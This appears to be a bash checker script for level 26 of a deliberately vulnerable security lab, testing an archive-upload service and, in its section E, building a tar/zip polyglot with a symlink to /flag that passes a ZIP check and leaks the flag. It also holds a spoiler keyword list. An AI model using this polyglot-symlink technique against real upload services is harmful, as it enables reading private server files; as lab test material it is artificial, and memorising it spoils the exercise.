#!/usr/bin/env bash
set -euo pipefail

LEVEL_DIR="$(cd "$(dirname "$0")/.." && pwd)"
PORT="${LAB_PORT:-18326}"
BASE="http://127.0.0.1:$PORT"
PASS=0
FAIL=0

check() {
  local name="$1" expected="$2" actual="$3"
  if [ "$expected" = "$actual" ]; then
    PASS=$((PASS+1)); printf '[PASS] %s\n' "$name"
  else
    FAIL=$((FAIL+1)); printf '[FAIL] %s | expected: %s | actual: %s\n' "$name" "$expected" "$actual"
  fi
}
check_true() {
  local name="$1" actual="$2"
  if [ "$actual" = "1" ]; then
    PASS=$((PASS+1)); printf '[PASS] %s\n' "$name"
  else
    FAIL=$((FAIL+1)); printf '[FAIL] %s | expected: 1 | actual: 0\n' "$name"
  fi
}
has() { if grep -q -- "$2" <<<"$1"; then echo 1; else echo 0; fi; }
code_of() { tail -n 1 <<<"$1"; }
body_of() { sed '$d' <<<"$1"; }
json_val() { python3 -c "import json,sys; print(json.loads(sys.stdin.read())$1)" 2>/dev/null || true; }

cleanup() {
  printf '[*] cleanup: docker compose down -v\n'
  docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" down -v >/dev/null 2>&1 || true
}
trap cleanup EXIT

wait_ready() {
  local n=0
  until curl -sf "$BASE/healthz" >/dev/null 2>&1; do
    n=$((n+1))
    if [ "$n" -ge 60 ]; then
      printf '[FAIL] service not ready | expected: 200 | actual: timeout\n'
      exit 1
    fi
    sleep 1
  done
}

printf '[*] build and start level 26\n'
docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" up -d --build >/dev/null
wait_ready

# ---------- A. service and isolation ----------
printf '[*] A. service and isolation\n'
HEALTH=$(curl -sS -w '\n%{http_code}' "$BASE/healthz")
check "healthz HTTP 200" "200" "$(code_of "$HEALTH")"
check_true "healthz status ok" "$(grep -q '"status".*"ok"' <<<"$(body_of "$HEALTH")" && echo 1 || echo 0)"
LOCAL_ADDR=$(ss -tln | grep ":$PORT " | awk '{print $4}' | head -1)
check "port bound only on loopback" "127.0.0.1:$PORT" "$LOCAL_ADDR"
PRIV=$(docker inspect quire-26 --format '{{.HostConfig.Privileged}}')
check "container not privileged" "false" "$PRIV"
MEM=$(docker inspect quire-26 --format '{{.HostConfig.Memory}}')
check_true "memory limit set" "$([ "$MEM" != "0" ] && echo 1 || echo 0)"
MOUNTS=$(docker inspect quire-26 --format '{{json .Mounts}}')
check_true "named data volume mounted" "$(has "$MOUNTS" '26-format-convert_quire-26-data')"
check_true "no host path mounts" "$([ -z "$(grep -o '/home/\|/root/\|/etc/' <<<"$MOUNTS")" ] && echo 1 || echo 0)"

# ---------- B. pages and shell ----------
printf '[*] B. pages and shell\n'
for pg in "/" "/convert"; do
  R=$(curl -sS -w '\n%{http_code}' "$BASE$pg")
  check "page $pg HTTP 200" "200" "$(code_of "$R")"
done
HOME_HTML=$(curl -sS "$BASE/")
check_true "sidebar rendered" "$(has "$HOME_HTML" 'qd-sidebar')"
check_true "empty jobs hint shown" "$(has "$HOME_HTML" '解包作业')"
CONVERT_HTML=$(curl -sS "$BASE/convert")
check_true "upload form present" "$(has "$CONVERT_HTML" 'convert-form')"
check_true "shared stylesheet served" "$(has "$(curl -sS "$BASE/static/quire.css")" '.qd-sidebar')"
check_true "shared script served" "$(has "$(curl -sS "$BASE/static/quire.js")" 'window.qd')"
R=$(curl -sS -w '\n%{http_code}' "$BASE/jobs/99999")
check "unknown job page HTTP 404" "404" "$(code_of "$R")"
LEAK=0
for pg in "/" "/convert" "/healthz" "/static/quire.css" "/static/quire.js"; do
  B=$(curl -sS "$BASE$pg")
  if grep -qiE 'symlink|CVE-|vulnerability|exploit|bypass|traversal|is_zipfile|patool|flag\{|/flag' <<<"$B"; then LEAK=1; fi
done
check "no spoiler keywords on pages/assets" "0" "$LEAK"

# ---------- C. normal business ----------
printf '[*] C. normal business\n'
TMPDIR=$(mktemp -d)
python3 - "$TMPDIR" <<'PY'
import sys, zipfile, tarfile, io, os
d = sys.argv[1]
# normal zip
with zipfile.ZipFile(d + '/normal.zip', 'w') as z:
    z.writestr('guide.txt', 'hello quire 26')
    z.writestr('docs/nested.txt', 'nested content')
# normal tar (should be rejected by the integrity gate)
with tarfile.open(d + '/normal.tar', 'w') as t:
    data = b'tar content\n'
    i = tarfile.TarInfo(name='readme.txt'); i.size = len(data)
    t.addfile(i, io.BytesIO(data))
# corrupt zip
open(d + '/corrupt.zip', 'wb').write(b'PK\x03\x04broken')
# zip with a symlink entry (pure zip negative control)
zi = zipfile.ZipInfo('leak.txt')
zi.external_attr = 0o120777 << 16  # unix symlink mode
with zipfile.ZipFile(d + '/zipsym.zip', 'w') as z:
    z.writestr(zi, '/flag')
    z.writestr('a.txt', 'plain file')
# empty zip
with zipfile.ZipFile(d + '/empty.zip', 'w') as z:
    pass
PY
R=$(curl -sS -w '\n%{http_code}' -F "archive=@$TMPDIR/normal.zip" "$BASE/api/extract")
check "normal zip upload HTTP 200" "200" "$(code_of "$R")"
check "integrity check reports zip" "zip" "$(body_of "$R" | json_val "['detection']['integrity_check']")"
check "engine detects zip" "zip" "$(body_of "$R" | json_val "['detection']['engine_format']")"
check_true "file list contains guide.txt" "$(has "$(body_of "$R")" 'guide.txt')"
check_true "file list contains nested file" "$(has "$(body_of "$R")" 'docs/nested.txt')"
JOB1=$(body_of "$R" | json_val "['job_id']")
R=$(curl -sS -w '\n%{http_code}' "$BASE/api/jobs/$JOB1/files")
check "job files HTTP 200" "200" "$(code_of "$R")"
check "preview content matches" "hello quire 26" "$(body_of "$R" | json_val "['files']['guide.txt']")"
check "nested preview content matches" "nested content" "$(body_of "$R" | json_val "['files']['docs/nested.txt']")"
JOBPAGE=$(curl -sS "$BASE/jobs/$JOB1")
check_true "job page lists file" "$(has "$JOBPAGE" 'guide.txt')"
check_true "job page shows preview content" "$(has "$JOBPAGE" 'hello quire 26')"
check_true "job page shows detection zip" "$(has "$JOBPAGE" 'zip')"
check_true "index lists job" "$(has "$(curl -sS "$BASE/")" "#$JOB1")"

# ---------- D. boundary and negative controls ----------
printf '[*] D. boundary and negative controls\n'
R=$(curl -sS -w '\n%{http_code}' -X POST "$BASE/api/extract")
check "missing file field HTTP 400" "400" "$(code_of "$R")"
check_true "missing file error is neutral" "$(has "$(body_of "$R")" '请选择要上传的转换包')"
R=$(curl -sS -w '\n%{http_code}' -F "archive=@$TMPDIR/normal.tar" "$BASE/api/extract")
check "pure tar rejected by integrity gate" "415" "$(code_of "$R")"
check_true "gate error is neutral" "$(has "$(body_of "$R")" '仅支持 ZIP 格式')"
R=$(curl -sS -w '\n%{http_code}' -F "archive=@$TMPDIR/corrupt.zip" "$BASE/api/extract")
check "corrupt zip rejected" "415" "$(code_of "$R")"
R=$(curl -sS -w '\n%{http_code}' -F "archive=@/etc/hostname;filename=random.bin" "$BASE/api/extract")
check "non archive rejected" "415" "$(code_of "$R")"
R=$(curl -sS -w '\n%{http_code}' -F "archive=@$TMPDIR/empty.zip" "$BASE/api/extract")
check "empty zip accepted" "200" "$(code_of "$R")"
check_true "empty zip has no files" "$(grep -qE '"files"\s*:\s*\[\]' <<<"$(body_of "$R")" && echo 1 || echo 0)"
R=$(curl -sS -w '\n%{http_code}' "$BASE/api/jobs/99999/files")
check "unknown job api HTTP 404" "404" "$(code_of "$R")"
# pure zip carrying a symlink entry must NOT leak: zipfile extracts it as a plain file
R=$(curl -sS -w '\n%{http_code}' -F "archive=@$TMPDIR/zipsym.zip" "$BASE/api/extract")
check "zip with symlink entry HTTP 200" "200" "$(code_of "$R")"
JOB2=$(body_of "$R" | json_val "['job_id']")
LEAK_CONTENT=$(curl -sS "$BASE/api/jobs/$JOB2/files" | json_val "['files']['leak.txt']")
check "pure zip symlink stays inert text" "/flag" "$LEAK_CONTENT"
check_true "pure zip does not leak flag" "$([ -z "$(grep -o 'flag{' <<<"$LEAK_CONTENT")" ] && echo 1 || echo 0)"

# ---------- E. exploit: detection divergence + symlink preserved ----------
printf '[*] E. exploit: polyglot passes zip gate, unpacks as tar\n'
python3 - "$TMPDIR" <<'PY'
import sys, zipfile, tarfile, io
d = sys.argv[1]
# inner real zip
buf = io.BytesIO()
with zipfile.ZipFile(buf, 'w') as z:
    z.writestr('a.txt', 'inner zip payload')
inner = buf.getvalue()
# polyglot: tar at the start (with symlink), zip bytes as the last member
with tarfile.open(d + '/payload.tar', 'w') as t:
    li = tarfile.TarInfo(name='leak.txt')
    li.type = tarfile.SYMTYPE
    li.linkname = '/flag'
    t.addfile(li)
    zi = tarfile.TarInfo(name='a.zip'); zi.size = len(inner)
    t.addfile(zi, io.BytesIO(inner))
PY
check "polyglot passes zipfile.is_zipfile" "True" "$(python3 -c "import zipfile; print(zipfile.is_zipfile('$TMPDIR/payload.tar'))")"
R=$(curl -sS -w '\n%{http_code}' -F "archive=@$TMPDIR/payload.tar" "$BASE/api/extract")
check "polyglot upload HTTP 200" "200" "$(code_of "$R")"
check "gate judged zip" "zip" "$(body_of "$R" | json_val "['detection']['integrity_check']")"
check "engine judged tar" "tar" "$(body_of "$R" | json_val "['detection']['engine_format']")"
check_true "leak.txt listed" "$(has "$(body_of "$R")" 'leak.txt')"
check_true "a.zip listed" "$(has "$(body_of "$R")" 'a.zip')"
JOB3=$(body_of "$R" | json_val "['job_id']")
LEAKED=$(curl -sS "$BASE/api/jobs/$JOB3/files" | json_val "['files']['leak.txt']")
check_true "leak.txt content contains flag" "$(has "$LEAKED" 'flag{')"
CONTAINER_FLAG=$(docker exec quire-26 cat /flag 2>/dev/null | tr -d '\r')
check "leaked content is the real flag" "$CONTAINER_FLAG" "$(tr -d '\r' <<<"$LEAKED")"
LINK_DIR=$(docker exec quire-26 sh -c 'for d in /data/jobs/*/out; do [ -L "$d/leak.txt" ] && echo "$d"; done; true' 2>/dev/null | head -1 || true)
check_true "symlink member found on disk" "$([ -n "$LINK_DIR" ] && echo 1 || echo 0)"
LINK_TYPE=$(docker exec quire-26 stat -c '%F' "$LINK_DIR/leak.txt" 2>/dev/null || true)
check "extracted member is a real symlink" "symbolic link" "$LINK_TYPE"
check_true "job page shows leaked flag" "$(has "$(curl -sS "$BASE/jobs/$JOB3")" 'flag{')"

# ---------- F. reset and retest ----------
printf '[*] F. reset and retest\n'
docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" down -v >/dev/null
docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" up -d >/dev/null
wait_ready
HOME2=$(curl -sS "$BASE/")
check_true "jobs gone after reset" "$(has "$HOME2" '还没有解包作业')"
check_true "symlink gone after reset" "$([ -z "$(docker exec quire-26 sh -c 'ls /data/jobs 2>/dev/null')" ] && echo 1 || echo 0)"
R=$(curl -sS -w '\n%{http_code}' -F "archive=@$TMPDIR/normal.zip" "$BASE/api/extract")
check "reimport after reset HTTP 200" "200" "$(code_of "$R")"
check "healthz after reset" "200" "$(code_of "$(curl -sS -w '\n%{http_code}' "$BASE/healthz")")"

rm -rf "$TMPDIR"
printf '\n========== summary ==========\n'
printf 'pass: %d, fail: %d\n' "$PASS" "$FAIL"
if [ "$FAIL" -gt 0 ]; then exit 1; fi
